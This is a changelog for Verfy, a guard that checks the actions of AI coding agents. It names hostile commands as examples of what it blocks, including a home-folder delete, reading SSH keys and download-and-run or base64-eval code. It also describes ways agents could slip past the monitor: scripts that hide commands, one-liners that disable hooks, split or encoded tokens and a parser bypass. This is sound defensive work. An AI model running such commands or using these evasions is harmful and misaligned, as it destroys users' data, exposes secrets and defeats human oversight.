- **Secrets hidden in encodings.** Arguments are decoded once from base64 (also URL-safe), hex and URL encoding and checked for keys and tokens again, and two arguments that follow each other are checked joined, so a token sent base64-encoded, or in two halves, is stopped like a plain one (VFY-SEC-001).
- **`verfy memory scan`** reads instruction files (CLAUDE.md, AGENTS.md, rules), skills, commands and the notes agents keep between sessions (Claude Code's project memory, Windsurf's memories), on this computer and in a repository, and shows each line that looks like a hidden instruction, invisible characters, a secret or an encoded blob, with its line number. Invisible characters are written out as `<U+XXXX>`. `--strict` fails a CI job.
- **`verfy advisories`** checks every MCP server configured here that runs through npx, bunx, uvx or pipx against Verfy's advisories (OSV), by the version written in the config or, when none is written, the one the registry serves today, and says which version fixes it.

## 0.37.0 (2026-12-01)

Limits for the task in hand, and least privilege learned from the ledger.

- **Missions.** `verfy mission start --purpose "fix the tests, open a PR" --allow-kind file_read --allow-kind file_write --allow-kind shell --deny-tool '*deploy*' --host github.com --hours 2` sets what one task may do, on top of the policy: tools and kinds to allow (only these), deny or ask about, the only hosts network calls may reach, which agents it covers, and for how long (at most a day). When it runs out, the policy alone applies again, or with `--on-expiry stop` the agents stop until a person resumes them. It is signed with this computer's key, its start and end are receipts, and only a person at a terminal starts or ends one (VFY-SELF-003). The hook, the gateway and the ACS Guardian enforce it; the JavaScript engine does the same, checked against shared cases.
- **`verfy policy suggest`** reads the ledger and, for each agent with enough calls, suggests asking a person before the risky kinds it never used (payment, message, network, file_delete, sql, shell), plus the rules that asked and blocked most. It changes nothing; try the suggestion with `verfy policy simulate` first.
- `verfy agent token` is now on the list of commands only a person may run, like `mission start` and `mission end`.

## 0.36.0 (2026-11-30)

A receipt for what came of each call, not only for the decision, and network limits down to the method and path.

- **Result receipts.** Claude Code's PostToolUse hook (`verfy hook post-tool-use`, which `verfy setup --write` now adds) writes a second receipt for every call the PreToolUse hook let through: the same action and decision, and an outcome with `ok` or `error`, the salted hash of the tool's response, how long the call took, and `of`, the id of the decision's receipt. A blocked call gets none, because it never ran. It never blocks and prints nothing. Format: [docs/spec/receipt.md](docs/spec/receipt.md). Verfy Cloud takes the two new outcome fields; run `verfy setup --write` again to add the hook.
- **Network endpoints.** `network.endpoints` narrows a host to the methods and paths it lists, such as `{"host": "api.github.com", "allow": ["GET /repos/*", "POST /repos/*/issues"], "then": "deny"}`. The method comes from a fetch tool's `method` argument and from curl and wget flags; a method Verfy cannot tell matches only `*`. A cloned policy may add entries, and every matching entry must allow a request. The JavaScript engine does the same, checked against shared cases.
- What of the 30 November list is not built, and why, is in [docs/SECURITY_LIMITATIONS.md](docs/SECURITY_LIMITATIONS.md).

## 0.35.0 (2026-11-30)

The parts of the trust layer that 0.34.0 left out: whose agent it is, what each agent may do, whether anything got past Verfy, and evidence checked by someone other than Verfy.

- **Limits per agent.** `"agents"` in the policy gives one agent, or a `*` pattern of them, its own tool and kind lists: `{"codex": {"kinds": {"ask": ["shell"]}}, "ci-*": {"kinds": {"deny": ["payment"]}}}`. They only add limits, also to a trusted tool, and a cloned policy may add them too. The JavaScript engine does the same, checked against shared cases. SDK rules take `"agent"` too, so one agent may pay up to 50 and another up to 500.
- **Agent identities others can check.** `verfy agent did NAME` prints the agent's and the owner's W3C did:key; `verfy agent token NAME --ttl 15m --scope refund --aud URL` issues a JWT (EdDSA, RFC 8037) that the owner signs for the agent, at most a day and never past its certificate, with the agent's key in `cnf` (RFC 7800); `verfy agent token-verify` checks it, revocations included. A test checks one with node:crypto alone.
- **`verfy coverage`**: the tool calls Claude Code made on this computer that never reached Verfy, from its own transcripts, per session since Verfy's first receipt: no receipt at all (the hook was off), fewer receipts than calls, or covered. It reads a 500 MB transcript in seconds and writes nothing.
- **Independent witnesses.** `verfy log cosign` checks that Verfy's log only grew (as `verfy log watch` does), checks Verfy's signature on its C2SP checkpoint, and cosigns it with this computer's key in the format other transparency-log witnesses use (c2sp.org/tlog-cosignature): never a smaller tree than before, and a fork is refused. `verfy log cosigned FILE --witness KEY` checks a cosignature offline.
- **Signed registry facts.** `/servers/<id>/facts.json` now carries Verfy's signed statement (`verfy.witness/1`, type `registry_facts`, with the hash of the facts); `verfy facts SERVER` fetches them and checks the signature with the key at /.well-known/verfy-witness.json.
- **Compliance mappings**: `verfy evidence --framework nist-ai-rmf` (NIST AI RMF 1.0) and `owasp-asi` (OWASP Top 10 for Agentic Applications 2026), next to SOC 2, ISO/IEC 42001, AIUC-1 and the EU AI Act.

## 0.34.0 (2026-11-30)

Verfy can be the Guardian for the OWASP Agent Control Standard, sends its ledger to OpenTelemetry, and calls its dispute rules what they are.

- **Verfy as an OWASP ACS Guardian** ([docs/ACS.md](docs/ACS.md)). The Agent Control Standard (ACS 0.1.0, OWASP GenAI Security Project) lets an agent framework ask a separate Guardian before each step. `verfy acs serve` is one: it answers `handshake/hello`, `system/ping` and `steps/toolCallRequest`, judged by the same code as `verfy hook` (the rules, the policy in force, scripts read before they run), with a signed receipt for every call. Requests and answers are signed with HMAC-SHA256 as section 10 sets (HKDF per session, JCS, canonical base64), checked against the specification's key-derivation example and the reference adapters' known answers; old timestamps, repeated request ids and nonces are refused with ACS's error codes. `verfy acs init` makes the secret, which agents may not read (VFY-SELF-006); `verfy acs try "rm -rf ~"` sends one signed call. Not implemented: modify, defer, provenance, chain hashes, wrapped MCP and A2A methods; it has not been run against ACS's conformance suite, so it claims no profile. The same page maps the OWASP Top 10 for Agentic Applications (2026) to what Verfy does and does not do.
- **OpenTelemetry export**: `verfy export --format otel` writes the ledger as one OTLP/JSON logs request, a record per receipt with OpenTelemetry's GenAI attributes (`gen_ai.tool.name`, `gen_ai.agent.name`, `session.id`) and `verfy.*` for the rest; `--to http://localhost:4318/v1/logs` sends it to a collector. Hashes, never arguments.
- **Attribution rules**: the responsibility rules of 0.33.0 are now called attribution rules (`verfy.attribution/1`, [docs/ATTRIBUTION_RULES.md](docs/ATTRIBUTION_RULES.md)), because they say whose side an action came from, not who must pay. The rules did not change, a claim now carries `attribution`, and claims built with 0.33.0 still check out.
- **Format pages** for passkey approval proofs ([docs/spec/approval.md](docs/spec/approval.md)) and claims ([docs/spec/claim.md](docs/spec/claim.md)); the format index lists all four implementations (Python, JavaScript, Go, Rust) and every shared test vector.

## 0.33.0 (2026-11-28)

Who answers for an agent's action, as open rules, and one file for whoever settles a dispute.

- **Open responsibility rules** (`verfy.liability/1`, [docs/RESPONSIBILITY_RULES.md](docs/RESPONSIBILITY_RULES.md)): nine fixed rules that read the signed evidence and name the side the action came from: nobody (it was blocked), the agent's operator, the person who approved it with a passkey, or the tool's author when the tool changed from the locked one. No model, no judgement of intent; what they leave open is written down. `verfy claim rules` prints them.
- **`verfy claim`**: `build` puts the dispute record, the ledger's check, the passkey approvals checked offline, whether the tool matched `verfy.lock`, the rule's answer and, when there is one, the arbitrator's verdict from Verfy Cloud into one signed file (`verfy.claim/1`). `verify` checks all of it again, offline, including that the rule matches the evidence, so a claim cannot name a different party under a valid signature. Nothing is sent: Verfy has no insurance or arbitration partner yet.
- **Signatures inside AP2 mandates**: `verfy mandate check --key signer.jwk` also checks the merchant's signature in a CartMandate or the person's in a PaymentMandate (ES256, EdDSA, RS256; `exp` and `nbf`), VFY-MDT-006. The x402 payment signature (EIP-712 on secp256k1) is still left to the payment network.

## 0.32.0 (2026-11-27)

Passkey approvals can be checked anywhere, and the trust registry gives facts release by release.

- **Every verifier checks passkey approvals.** The JavaScript engine (`checkApprovals`, also in the browser), the Go package (`verfy.CheckApprovals`; `verfy-verify` reports them) and the Rust crate (`verfy_verify::check_approvals`) now check the passkey signatures receipts carry since 0.31.0, the same way `verfy verify` does and with the same messages: the challenge (request, arguments' hash, decision), the site, that the person was verified, and the ES256, EdDSA or RS256 signature. All four run the same vectors (`tests/fixtures/passkey_proofs.json`, made with node:crypto). Go stays on its standard library; the Rust crate adds RustCrypto's `p256` and `rsa`.

**Verfy Cloud**
- **Facts per release** (`/servers/<id>/facts.json`, `verfy.facts/1`): for each release of an MCP server on /servers, when it came out, whether it started in the research run, the tools it added, removed and changed, Verfy's automatic check and any review by a person of that version, and the Verfy Advisories whose OSV ranges cover it. Facts with dates, not a score.

## 0.31.0 (2026-11-27)

A passkey approval is now part of the receipt, and anyone can check it.

- **Passkey approvals in the receipt.** When a teammate approves a call in Verfy Cloud with a passkey (Face ID, a fingerprint, a security key), the gateway and the SDK's `Recorder` write the approval and the passkey's signature into that call's receipt (`decision.approval`). The signature covers the request, the hash of the call's arguments (the receipt's own `args_sha256`) and the decision.
- **`verfy verify` checks them offline**: the challenge, the site, that the person was verified (Face ID, fingerprint or PIN) and the signature, for ES256, EdDSA and RS256 passkeys, in pure Python with no new dependency. A proof for other arguments, another request or another site fails the check.
- **Personal data**: a passport's machine-readable zone (VFY-DLP-007, with all four ICAO 9303 check digits) and many phone numbers at once, a customer list (VFY-DLP-006, the same `dlp.bulk` threshold as email addresses), ask before they leave. 91 guard rules.

**Verfy Cloud**
- **Approve with passkey from Slack and Telegram**: a button opens the request on the phone, in the right organization, where Face ID or a fingerprint approves it. Organizations that approve only with a passkey get that button and Reject, not a plain Approve.
- **Agents**: a dashboard page with every agent that left receipts, its calls, what was blocked, what needed a person and who approved, and its most used tools; receipts filter by agent.
- **Verfy Advisories as OSV records**: `/advisories/all.json` and `/advisories/<ID>.json` (OSV 1.6.0) for osv-scanner and other tools.
- **The transparency log as a C2SP checkpoint**: `/api/v1/log/checkpoint` is the log's head as a signed note, the format standard witnesses and monitors read; its verifier key is in `/.well-known/verfy-witness.json`.
- The home page said 78 rules in one place and 89 in another; it now says 91 in both.

## 0.30.0 (2026-11-27)

Disputes reach a person who decides, approvals reach Slack and email, and Verfy Verified gets its two other levels.

**CLI**
- **`verfy dispute send FILE`** checks a record from `verfy dispute open` and puts it on your team's Disputes page in Verfy Cloud, from an enrolled device. The record is sent whole: its claim, its findings and the one receipt it is about.
- **The JavaScript recorder as a file on each release**: `npm install https://github.com/verfy-dev/verfy/releases/download/cli-v0.30.0/verfy-dev-receipts-0.30.0.tgz` installs `@verfy-dev/receipts` (Node.js recorder, Vercel AI SDK wrapper, engine, types) without the npm registry. It is in SHA256SUMS and signed with Sigstore like the other files.

**Verfy Cloud**
- **Disputes**: a page where a team keeps dispute records (Verfy checks the signature, the receipt inside and the finding before keeping one) and names an arbitrator, who opens it by a private link and records one verdict with reasons. The verdict downloads as a `verfy.verdict/1` file and goes into the audit log. Verfy does not judge, and nobody pays out through Verfy: there is no insurance or arbitration partner yet.
- **Approve from Slack**: a call that waits for a person now comes with Approve and Reject buttons in Slack, as tool changes already did, under the same rules as the dashboard (owners and admins who named their own Slack member ID; two-person rules; passkey-only organizations still need a passkey).
- **Email**: a notification channel that writes to one member's own address, with a link to decide in Verfy. Nobody approves from the email itself, because mail scanners open links. It turns on where the server has a mail service (`RESEND_API_KEY`, `EMAIL_FROM`); verfy.dev does not have one yet.
- **Verfy Verified, reviewed by a person**: maintainers and users ask for a review of one version on its /servers page; a person at Verfy reads the code and tools and writes, publicly and dated, what they did, with an end date. A review can be withdrawn with a public reason. The badge says "reviewed" while one is in force. None has been done yet.
- **Verfy Verified, monitored**: every day npm or PyPI is asked for each server's newest release; a server page says when it is newer than the version the automatic check covered.

## 0.29.0 (2026-11-27)

People stay in charge, rules are easier to write, and receipts reach other tools.

**A person in charge**
- **`verfy stop`** blocks every action of every agent on this computer at once (VFY-STOP-001), or of one agent with `--agent cursor` (or `mcp:<server>` for one MCP server). Hooks, the MCP gateway and the SDK's `Recorder.guard` all answer it. Only `verfy resume`, typed by a person at a terminal, starts them again. A team can stop all its devices from Verfy Cloud: the team policy then carries `"stop"`.
- **`verfy breakglass`** opens emergency access for up to four hours: the rules that ask are waived, or only the rules named with `--rule` (also rules that block). What guards Verfy, a stop and protected paths are never waived. Every action in that time carries `decision.breakglass` in its receipt, and opening and closing the window are receipts too. It needs a person at a terminal and a reason.
- **`verfy today`**: what your agents did today, in plain words, from the receipts: how many actions, what was blocked and asked about, what emergency access let through, whether the chain checks out. Fixed text, no model.
- Agents cannot run `verfy resume`, `verfy breakglass`, `verfy policy observe`, `verfy rule add|remove`, `verfy policy pack` or `verfy agent create|revoke` (VFY-SELF-003).

**Rules**
- **Rules in plain English**: `verfy rule add "ask before payments over 50"` turns a sentence into an exact policy change by fixed patterns, shows it, and writes it after you say yes. A sentence it does not cover is refused with the forms that work; no model decides what a sentence means, and the decision on each action is made by the written rule. `verfy rule explain`, `list`, `remove`.
- **Rule packs**: `verfy policy pack add github | databases | slack | payments | email | cloud`: ready rules for common tools (repository deletion blocked, DELETE without WHERE asks, @channel asks, refunds and payouts ask, mail forwarding blocked, `terraform destroy` blocked, ...). `remove` takes a pack out again.
- **Observe mode**: `verfy policy observe` blocks nothing and records in each receipt what would have happened (`decision.would`); `verfy today` lists it; `verfy policy enforce` ends it. What guards Verfy, a stop and protected paths stay on. A cloned project policy can end observe mode, never start it.
- **The simulator**: `verfy policy simulate new.json` checks a policy against the tool calls agents already made (Claude Code's transcripts on this computer, or a file of actions) and lists every action whose answer would change, before you turn it on.
- **Personal data leaving the computer** (VFY-DLP-001..005): payment card numbers (with a Luhn check), IBANs (with the check digits), US social security numbers, five or more email addresses at once, and patterns you name (`dlp.patterns`, for customer IDs and the like) in an outgoing request, message, upload or browser input ask (`dlp.personal`: ask, deny or off). The value is never repeated in the message.
- **Browser agents** (VFY-WEB-001, 002): a click on "Place order", "Buy now", "Pay", "Checkout", "Subscribe" and the like asks; typing into a password, card number, CVV or one-time code field asks. Works for Playwright, Puppeteer and other browser MCP tools that name the element.
- **Wider spending limits**: `payments.monthly_budget` (VFY-PAY-007), per-merchant limits per payment and per day (`payments.merchants`, VFY-PAY-008), per-category limits per payment, day and month by category name or MCC (`payments.categories`, VFY-PAY-009), and `payments.unknown_recipient: "deny"` to pay only the listed recipients. The MCP gateway keeps the totals on this computer (`spend.json`: amounts, payees and categories only).
- The guard now has 89 rules (78 in 0.28.1).

**Receipts and evidence**
- **Time stamps from an independent authority** (RFC 3161): `verfy timestamp` has DigiCert's public time stamp service (or `--tsa URL`) sign the ledger head; only the hash leaves the computer. `verfy timestamp verify FILE.tsr` checks the hash, the time and which receipt it covers, and the authority's signature with OpenSSL when you pass its CA certificates.
- **Show one part of a receipt**: with `"receipts": {"field_hashes": true}` each argument also gets its own salted hash (`action.args_fields`); `verfy disclose --seq N --show amount,payee` hands over the signed receipt and only those values; the other arguments cannot be guessed from their hashes.
- **Evidence packs**: `verfy evidence` writes one zip for an auditor: a summary, the receipts mapped to SOC 2, ISO/IEC 42001, AIUC-1 and EU AI Act controls, `report.html`, `report.pdf`, the ledger and how to check it.
- **Export**: `verfy export --format ocsf` (OCSF 1.3.0 API Activity events for a SIEM), `acta` (the envelope of the IETF draft draft-farley-acta-signed-receipts-04) and `aar` (the IETF draft draft-sahu-agent-action-receipts-00, checked against that draft's own test vector). `verfy export verify` checks the two signed formats.
- **Verifier libraries in Go and Rust** (`verifiers/`), next to Python and JavaScript, all tested in CI against the same receipt and canonical JSON vectors.
- **Disputes**: `verfy dispute open --seq N --claim "..."` writes a signed record with the receipt, the chain check and a first finding made by fixed rules (blocked, approved by a person, emergency access, observe mode, allowed by the policy). It is evidence, not a judgement: Verfy has no arbitration or insurance partner.

**Agents working for agents**
- **Agent keys**: `verfy agent create NAME` gives an agent its own signing key and a certificate signed by your key, so receipts prove whose agent acted; `verfy agent revoke` withdraws it; `verfy agent verify` checks a certificate and the agent's ledger. `Recorder(key=...)` signs with it.
- **Hand-overs**: `Recorder.delegate(...)` signs a hand-over to another agent's key with the actions it may take, stricter limits and an end time, and records it; `Recorder(delegation=...)` refuses what is outside it (VFY-DLG-001), and each receipt names the hand-over. A hand-over made under another can only narrow it. `identity.verify_chain` checks the whole chain.
- **Mandates**: `verfy mandate check` and `verfy.mandate.check` compare a payment with an AP2 intent, cart or payment mandate or x402 payment requirements: amount, currency, payee, expiry (VFY-MDT-001..005). Signatures inside the mandate belong to the payment network and are not checked here.
- TypeScript: the engine's types gain `would`, `breakglass`, `waived`, `CheckContext`, `settle` and `stopped`.

Not built, and listed on /security#next: passkey (Face ID, fingerprint) signatures bound to an action, which need Verfy Cloud; insurance-backed undo and human arbitration, which need partners; selling paid plans (Paddle or Lemon Squeezy), which needs an adult's account; SAML single sign-on.

## 0.28.1 (2026-11-26)

- **The hook is about a third faster.** `verfy hook <event>` now loads only what the hook needs (new `entry.py` and `hookenv.py`; the `verfy` command starts at `verfy.entry:main`), `import verfy` loads its public names when they are first used, the HTTP client is loaded only by a device enrolled in a team, and the hook's own state files (scripts, adaptive) are no longer flushed to disk on every call; receipts still are. Measured on a Windows 11 laptop (12-core AMD, Python 3.14), a whole hook run with a signing key, from starting Python to the answer: median 419 ms in 0.28.0, 272 ms now. One check inside a running process (the gateway, the SDK) takes a median of 0.5 ms. `tests/test_fast_hook.py` checks that the short path answers exactly as the full CLI does.

## 0.28.0 (2026-11-26)

- **Inline code can no longer switch Verfy off with a question you might approve.** `python -c`, `node -e` and other one-liners that write, move or delete a hook settings file, `verfy.lock`, the policy or the Verfy install are denied (VFY-SELF-005, was ask); one that only names such a file still asks. Inline code that names an MCP config (`.mcp.json`, `.codex/config.toml`, Claude Desktop's config, ...) now asks; before, a one-liner writing `~/.codex/config.toml` through `pathlib` was allowed. An edit that takes Verfy out of an MCP config is denied (VFY-SELF-002); other edits there still ask.
- **A package a runner downloads is asked about the first time** (VFY-AD-004): `npx`, `bunx`, `npm exec`, `pnpm dlx`, `yarn dlx`, `uvx`, `uv tool run`, `pipx run`. A local bin of the project and `packages.allow` are not asked about; then the package is learned. `"adaptive": {"packages": "off"}` switches it off.
- **Allowlist mode**: with `shell.allow`, a program not on the list needs a person (VFY-SH-042). New template `allowlist`.
- **`verfy self-verify`**: checks the installed copy against pip's record, the wheel on PyPI and its provenance attestation from GitHub verfy-dev/verfy.
- **The sandbox closes more**: browser profiles (Chrome, Chromium, Brave, Edge, Firefox; macOS and Linux), the macOS keychains and cookies, the GitHub CLI token, `~/.git-credentials`, `~/.pypirc`, `~/.azure`, `~/.password-store`, `~/.terraform.d` and the 1Password CLI folder are not readable inside `verfy run --sandbox`.
- `verfy policy status` lists the package and allowlist settings.

## 0.27.1 (2026-11-26)

- **A false alarm in the scanner, found by Verfy's own weekly research.** `@azure-devops/mcp` 2.9.0 and 2.11.0 describe a filter that "neither include[s] nor exclude[s] secrets"; the scanner read "include ... secrets" as a request for sensitive data and rated the tool critical (VFY-SCAN-002). A match right after "neither" is now skipped, like one after "do not" or "never". Asking for secrets is still caught. `tests/test_scan_negation.py`.

## 0.27.0 (2026-11-26)

- **Safer defaults.** Two protections that had to be switched on are now on:
  - **After the agent reads outside text** (a web page, a search result, an MCP tool's answer), what can do harm waits for a person in agents with hooks: `git push`, uploading a local file, reading a key file, writing outside the project, messages, payments and deletes (VFY-SESSION-001). The new default value `"hooks"` leaves the MCP gateway alone, where nobody may be there to answer; `"ask"` covers it too, as before. A plain request to a site no longer counts unless `session.include_network` is true, so reading more of the web after a search goes on without a question. An upload of a local file now counts as harmful here even without `include_network`.
  - **A message waits for a person** (VFY-MSG-001): a tool that sends an email or a chat or channel post, with a recipient and a body, gets `ask`. `"messages": {"send": "allow" | "deny"}` changes it; `tools.trust` lets one tool through.
- **`verfy policy status`** prints what the policy in force turns on and off, in words, with the setting behind each line. `verfy setup` and `verfy init` print the same list.
- VFY-SESSION-001 no longer counts toward escalation: now that it is on by default, a push after reading the web is ordinary work, not a sign of an attack.
- The policy hash changes with the new default, so the receipt test vectors were made again.

## 0.26.6 (2026-11-23)

- **Text written into a documentation file is no longer read as commands.** A command like `cat >> notes.md <<'EOF' ... EOF` was blocked when the text mentioned a dangerous command (for example a recursive delete of the home folder), because every line of a here-document was checked as a command. Now a here-document is read as text when it only goes into documentation files (`.md`, `.txt`, `.rst`, `.adoc`, `.log`, `.csv`) through `cat` or `tee`, nothing around it is piped, run with sudo or substituted, and an unquoted body holds no `$(...)` or backticks. Anything else is checked line by line as before: a body piped into a shell or fed to one, written to a script or a shell profile, or run later in the same command. `tests/test_heredoc_data.py` covers both sides.

## 0.26.5 (2026-11-23)

- **The sandboxed editor terminal is no longer beta.** `verfy setup --sandbox-terminal on` (and the editor extension's "Open the terminal inside the sandbox") now checks that the sandbox is installed before it writes the editor's terminal profile: `srt` on macOS and Linux, and on Windows both `verfy` and `srt` inside WSL2. Before, a missing sandbox left VS Code, Cursor or Devin Desktop with a terminal that did not open, so the agent could run nothing. Now nothing is changed and Verfy says what to install. Turning it off always works.
- **Verfy Cloud's Slack buttons are no longer beta** on the website. A new test in Verfy Cloud checks the signature against the worked example on Slack's request-verification page, the `block_actions` request, the app manifest keys and every Block Kit limit.
- The root README has the website's headline, and the READMEs no longer call Verfy Cloud or the editor hooks beta.

## 0.26.4 (2026-11-23)

- **GitHub Copilot and Devin, checked against their hook references.** Their hooks are no longer marked beta. A new test, `tests/test_copilot_devin_spec.py`, sends each agent's documented input (Copilot's camelCase and PascalCase formats; Devin's `PreToolUse`) and accepts only the answers each reference describes. What it found is fixed:
  - **Copilot running Claude Code's hook.** Copilot also reads `.claude/settings.json` and runs `verfy hook pre-tool-use` from it, but reads only a top-level `permissionDecision`, so Verfy's Claude Code answer could be ignored there. Verfy now tells Copilot's call apart (it carries a `timestamp` and no transcript) and answers in Copilot's format.
  - **Devin shows why a call was blocked.** Besides exit code 2 and stderr, the reason now goes in `{"decision": "block", "reason": ...}` on stdout, where Devin's reference says it reads it.
  - **`COPILOT_HOME`** is honoured: `verfy hook install --copilot` writes to `$COPILOT_HOME/hooks/verfy.json` when it is set.
- `verfy hook install` no longer calls the Codex, Gemini CLI and Copilot hooks beta.

## 0.26.3 (2026-11-20)

- **The first minute.** `verfy` on its own now shows three steps (`verfy demo`, `verfy init`, `verfy doctor --live`) instead of forty commands; `verfy --help` still lists them all. `verfy demo` ends with the next step, and `verfy init` names `verfy doctor --live` among its next steps.
- **`verfy check` reads scripts too.** `verfy check python fix.py` reads `fix.py` the way the hook does, and shows every finding in it with the file and line, since a person asked.
- The README shows the script check in action.

## 0.26.2 (2026-11-20)

- **Cursor, checked against Cursor's hook reference.** The Cursor hook is no longer marked beta. A new test, `tests/test_cursor_spec.py`, sends every event Verfy registers with every field Cursor's reference lists and accepts only the answers each event takes. What it found is fixed:
  - **Files attached to a read** (`beforeReadFile`'s `attachments`) are checked like the file itself: attaching `~/.ssh/id_rsa` to a read of `notes.md` is denied.
  - **Cursor's Write tool** may send the file under `contents`; that key, and `file_content` and `new_content`, are now read as the file's text, so a secret or a script in it is checked before the write.
  - **MCP results with keys taken out** are answered as an object (`updated_mcp_tool_output`), as the reference says, also when the result arrived as a JSON string.
- **Hook input on Windows is read as UTF-8.** Python decoded the pipe with the system's code page (cp1251, cp1252, ...), which garbled a path with non-ASCII letters (`C:\Users\Жавохир\...`) and could make a hook fail into asking. The bytes are now decoded as UTF-8, with a byte-order mark or UTF-16 from PowerShell handled too. This was true of every agent's hook, Claude Code's included.
- **`verfy doctor --live` checks more of Cursor:** besides `ls` and `rm -rf ~`, a read of a project file must pass, and a read of `~/.ssh/id_rsa` and a write to Claude Code's settings must be stopped, sent as UTF-8 the way Cursor sends them.

## 0.26.1 (2026-11-20)

- **Fix: a script ending in an unfinished string with a backslash was let through unread.** Reading such a file stepped past its end, the script reader stopped, and the call kept only the rules' answer for the command (`python e.py`), so the `rm -rf ~` inside was not seen. A crafted file could use this to hide from 0.26.0's script reading. Found by the new fuzz test the same day.
- **What the script reader cannot parse now asks.** A file Verfy fails to read no longer drops the whole check: the other files of the call still count, and code the agent wrote that could not be read asks first (VFY-SCRIPT-002) instead of running unread.
- **Fuzzing.** `tests/fuzz_precheck.py` fuzzes the rule engine and the script reader with Atheris (`pip install atheris`, Linux, Python 3.11 or 3.12), and `tests/test_fuzz_smoke.py` runs the same targets on random inputs in every test run: no input may make them raise.
- The README shows the project's [OpenSSF Scorecard](https://scorecard.dev/viewer/?uri=github.com/verfy-dev/verfy).

## 0.26.0 (2026-11-20)

- **A script is read before it runs.** Until now the guard judged the command an agent ran, so `python fix.py` was checked as a command and `fix.py` itself was not; an agent could write the dangerous part into a file and run the file. Now, before such a command runs, Verfy reads the code it starts and checks it with the same rules:
  - scripts named on the command line, run by an interpreter (Python, Node.js, Deno, Bun, tsx, Ruby, Perl, PHP, bash, sh, zsh, PowerShell), run directly (`./x.sh`), sourced, a module of the project (`python -m pkg`), given inline (`python -c`, `node -e`) or in a here-document (`python - <<EOF`);
  - package scripts: `npm test`, `npm run build`, `npm install` (the project's install scripts), the same for yarn, pnpm and bun, and a Makefile's recipes for `make`;
  - code the agent wrote or changed in this session, when a command runs project code without naming it (a test runner such as pytest loading `conftest.py`, a build tool, an interpreter importing a module).
- **How a script is checked.** A shell script line by line, as commands. Other languages by what they hand to the shell (`os.system`, `subprocess`, `child_process`, `system`, backticks), what they delete (`shutil.rmtree`, `fs.rmSync`), the paths and URLs written in them (Verfy's own key named in pieces, a credential file in code that also uses the network, a denied host such as the cloud metadata address), and a script started from a script, three levels deep. A finding names the file and the line: `In fix.py, line 3: [VFY-SH-001] ...` (VFY-SCRIPT-001).
- **Who wrote it matters.** Code the agent wrote or changed in this session (a file tool, a shell redirect, `curl -o`, or any file changed since the session started) gets every finding. Code that was already in the project gets only what is blocked outright, so a project's own scripts do not ask each time they run; a cloned repository's `rm -rf ~` is still stopped. Code a runner only loads counts for what is blocked outright, so a script you approved once does not ask again on every later command.
- **What no one can read first is said so.** A script written by the same command that runs it, a download run right away (`curl -o x.sh ... && bash x.sh`) or a script too large to read asks first (VFY-SCRIPT-002). Code that decodes or downloads more code and runs it (`exec(base64.b64decode(...))`, `eval(atob(...))`) asks first (VFY-SCRIPT-003) and counts toward a session's escalation.
- Policy: `"scripts": {"read": "on" | "off"}`, on by default; a repository's policy can turn it on, not off. The files each session wrote are kept in `~/.verfy/scripts.json` for a day. The hook and the gateway both read scripts; a typical check takes a few milliseconds.
- **Limits.** Code that builds a command while it runs, reads it from elsewhere or loads modules the agent did not write is followed only as far as its text shows, and compiled programs are not read. A sandbox holds the rest (`verfy run --sandbox`; on Windows through WSL2).

## 0.25.0 (2026-11-20)

- **Receipts for any agent.** Any program can now sign a receipt for an action it took, not only a coding agent's tool calls: a refund, an email sent, a row deleted, a deploy. `verfy.Recorder(agent="refund-bot").record("refund", system="stripe", kind="payment", args={...})`, the `@rec.track(...)` decorator (plain and async functions; a raised exception is recorded as `error` and raised again) and the `with rec.action(...)` block write a `verfy.receipt/1` receipt with the same key and chain as the hook, so `verfy verify`, verfy.dev/verify and Verfy Cloud check it like any other. From any other language: `verfy record ACTION --system S --kind K --args JSON`.
  - Only salted hashes of the arguments and the result are kept unless you ask for the arguments (`include_args`, secrets redacted). Decimal, datetime, UUID, sets, dataclasses and pydantic models are recorded as data; integers beyond JavaScript's safe range become text so the Python and JavaScript engines sign the same bytes.
  - Anything Verfy Cloud would refuse is refused before anything is written, so one record can never stop later uploads. A record that fails after the action ran is logged and the program carries on. Threads and processes record at once without forking the chain; the key is created once even when two processes start together.
  - A record's `decision.policy_sha256` is `"none"`: no Verfy policy decided it.
- **Share links (Verfy Cloud).** `verfy share` (or `rec.share()`) uploads what is waiting and prints a link anyone can open to check one receipt: its signature, its place in the chain and when Verfy received it. `verfy share --agent` links to the device's whole record as numbers (receipts, kinds, outcomes, first and last), never one action's details. Links can expire (`--expires-days`) and be revoked in the dashboard. A receipt that carries its arguments cannot be shared.
- **Verfy's witness statement.** Each link and each answer of the new verification API carries a statement signed with Verfy Cloud's own Ed25519 key (`verfy.witness/1`): the receipt's hash, when it first reached Verfy and the state of the chain. `verfy witness verify proof.json` checks it offline with the key published at verfy.dev/.well-known/verfy-witness.json, and checks the receipt inside against the device key. A shared test vector keeps the Python and JavaScript signatures byte for byte the same.
- **The verification API (Verfy Cloud).** Insurers, auditors and marketplaces that check other teams' agents make a verifier key under Usage & API and call `GET /api/v1/verify/shares/{token}` or `POST /api/v1/verify/receipts` (does Verfy have this signed receipt, and since when). Every call is counted; the dashboard shows this month's receipts, records, links and checks.
- **Stop an action before it runs.** `Recorder(rules=[...])` checks rules before each tracked call: by kind, system or action name, with a limit on one action (`over`) or on today's total (`daily`), and `ask` or `deny`. A person approves an `ask` in Verfy Cloud's approval queue (`on_ask="team"`, which sees the rule and its message, never the arguments) or through your own function. A stopped call raises `verfy.ActionDenied`, never runs, and is recorded as `blocked` or `declined`. It fails closed: a missing amount counts as over the limit, an approver that cannot be reached declines, and daily totals are kept under a lock so two processes cannot both spend the last of a limit. Rules also come from `~/.verfy/policy.json` and the team policy (`"actions"`).
- **LangChain, the OpenAI Agents SDK and CrewAI.** `verfy.integrations.langchain.VerfyCallbackHandler`, `verfy.integrations.openai_agents.VerfyRunHooks` and `verfy.integrations.crewai.VerfyCrewHooks` record every tool call and check the rules before it, with nothing to change in the tools. Each is tested against the real framework (a CrewAI crew and an Agents SDK run with a model that makes no network call); none is a dependency. A call CrewAI's hook cannot check is blocked, because CrewAI runs the tool when a hook fails.
- **Node.js and the Vercel AI SDK.** `verfy-cli/js/verfy-node.mjs` records the same receipts from Node.js 18 and later; the tests check Node's receipts with Python and Python's with Node. `withVerfy(tools, rec)` (`verfy-ai-sdk.mjs`) records every tool call of a Vercel AI SDK agent, tested with a real `generateText` run. `node scripts/build-npm.mjs` builds both as the npm package `@verfy-dev/receipts` with types.
